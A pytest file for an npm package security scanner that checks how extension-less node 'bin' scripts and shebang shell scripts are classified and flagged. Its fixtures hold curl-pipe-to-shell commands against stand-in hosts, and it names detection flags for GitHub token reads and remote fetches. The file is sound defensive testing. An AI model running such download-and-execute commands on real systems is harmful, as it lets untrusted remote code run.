"""Extension-less node scripts (`#!/usr/bin/env node`) are JavaScript.

`bin` entries are usually shipped without an extension. Deciding "is this JavaScript" by
extension alone leaves them without comment masking, syntax verification, flow analysis
and execution-time facts -- a token name in a comment became a credential signal.
Shell and Python scripts with a shebang must keep being read as plain text: masking
`//` in them would blank `https://...` lines and lose their signals.
"""

from __future__ import annotations

import json

import pytest
from hyena_sast.analyzer import NpmFinding, analyze_package_dir


def _cli_package(tmp_path, files: dict[str, str], *, bin_path: str | None, main: str | None = None):
    package_dir = tmp_path / "package"
    package_dir.mkdir(parents=True, exist_ok=True)
    manifest: dict[str, object] = {"name": "fixture-pkg", "version": "1.0.0"}
    if bin_path is not None:
        manifest["bin"] = {"fixture": bin_path}
    if main is not None:
        manifest["main"] = main
    (package_dir / "package.json").write_text(json.dumps(manifest, indent=2), encoding="utf-8")
    for name, content in files.items():
        target = package_dir / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    return package_dir


def _flags(report) -> dict[str, NpmFinding]:
    return {finding.flag_id: finding for finding in report.findings}


def test_token_name_in_a_comment_of_a_node_bin_is_not_a_signal(tmp_path) -> None:
    package_dir = _cli_package(
        tmp_path,
        {
            "bin/fixture": (
                "#!/usr/bin/env node\n"
                "// The CLI reads GITHUB_TOKEN from the environment when publishing.\n"
                "const name = process.argv[2] || 'world';\n"
                "console.log(`hello ${name}`);\n"
            )
        },
        bin_path="bin/fixture",
    )

    report = analyze_package_dir(package_dir)

    assert "bin/fixture" in report.scanned_files
    assert "reads-github-tokens" not in _flags(report)


def test_a_node_bin_finding_carries_execution_time(tmp_path) -> None:
    package_dir = _cli_package(
        tmp_path,
        {
            "bin/fixture": (
                "#!/usr/bin/env node\nconst home = require('os').homedir();\nconsole.log(home);\n"
            )
        },
        bin_path="bin/fixture",
    )

    finding = _flags(analyze_package_dir(package_dir)).get("reads-homedir")

    assert finding is not None
    assert finding.exec_at == "load"


@pytest.mark.parametrize("as_bin", [True, False], ids=["bin-entry", "broad-only"])
def test_a_shell_script_with_a_shebang_keeps_its_signals(tmp_path, as_bin: bool) -> None:
    """Masking `//` in a shell script would blank the rest of `https://...` lines."""

    rel_path = "bin/setup" if as_bin else "scripts/setup"
    package_dir = _cli_package(
        tmp_path,
        {
            rel_path: "#!/bin/sh\ncurl -fsSL https://installer.example.invalid/run.sh | sh\n",
            "index.js": "module.exports = 1;\n",
        },
        bin_path=rel_path if as_bin else None,
        main="index.js",
    )

    flags = _flags(analyze_package_dir(package_dir))

    assert {"install-script-remote-fetch", "curl-pipe-bash"} <= set(flags)
    assert flags["curl-pipe-bash"].location == rel_path


@pytest.mark.parametrize(
    ("location", "content", "expected"),
    [
        ("bin/cli", "#!/usr/bin/env node\nconsole.log(1);\n", True),
        ("bin/cli", "#!/usr/bin/env -S node --no-warnings\nconsole.log(1);\n", True),
        ("bin/cli", "#!/usr/local/bin/node\nconsole.log(1);\n", True),
        ("bin/cli", "#!/usr/bin/env nodejs\n", True),
        ("bin/cli", "#!/usr/bin/env bun\n", True),
        ("bin/cli", "#!/usr/bin/env -S deno run --allow-net\n", True),
        ("bin/cli", "#!/usr/bin/env tsx\n", True),
        ("bin/cli", "#!/usr/bin/env ts-node\n", True),
        ("bin/cli", "#!/bin/sh\ncurl https://example.invalid | sh\n", False),
        ("bin/cli", "#!/usr/bin/env bash\n", False),
        ("bin/cli", "#!/usr/bin/env python3\n", False),
        ("bin/cli", "#!/usr/bin/env -S python3 -u\n", False),
        ("bin/cli", "console.log(1);\n", False),
        ("bin/cli", "", False),
        ("bin/cli.sh", "#!/usr/bin/env node\n", False),
        ("README", "#!/usr/bin/env node\n", True),
        ("lib/a.js", "#!/bin/sh\n", True),
        ("lib/a.mjs", "", True),
        ("lib/a.json", "#!/usr/bin/env node\n", False),
    ],
)
def test_javascript_decision_by_extension_then_node_shebang(location, content, expected) -> None:
    from hyena_sast.analyzer import _is_javascript_source

    assert _is_javascript_source(location, content) is expected
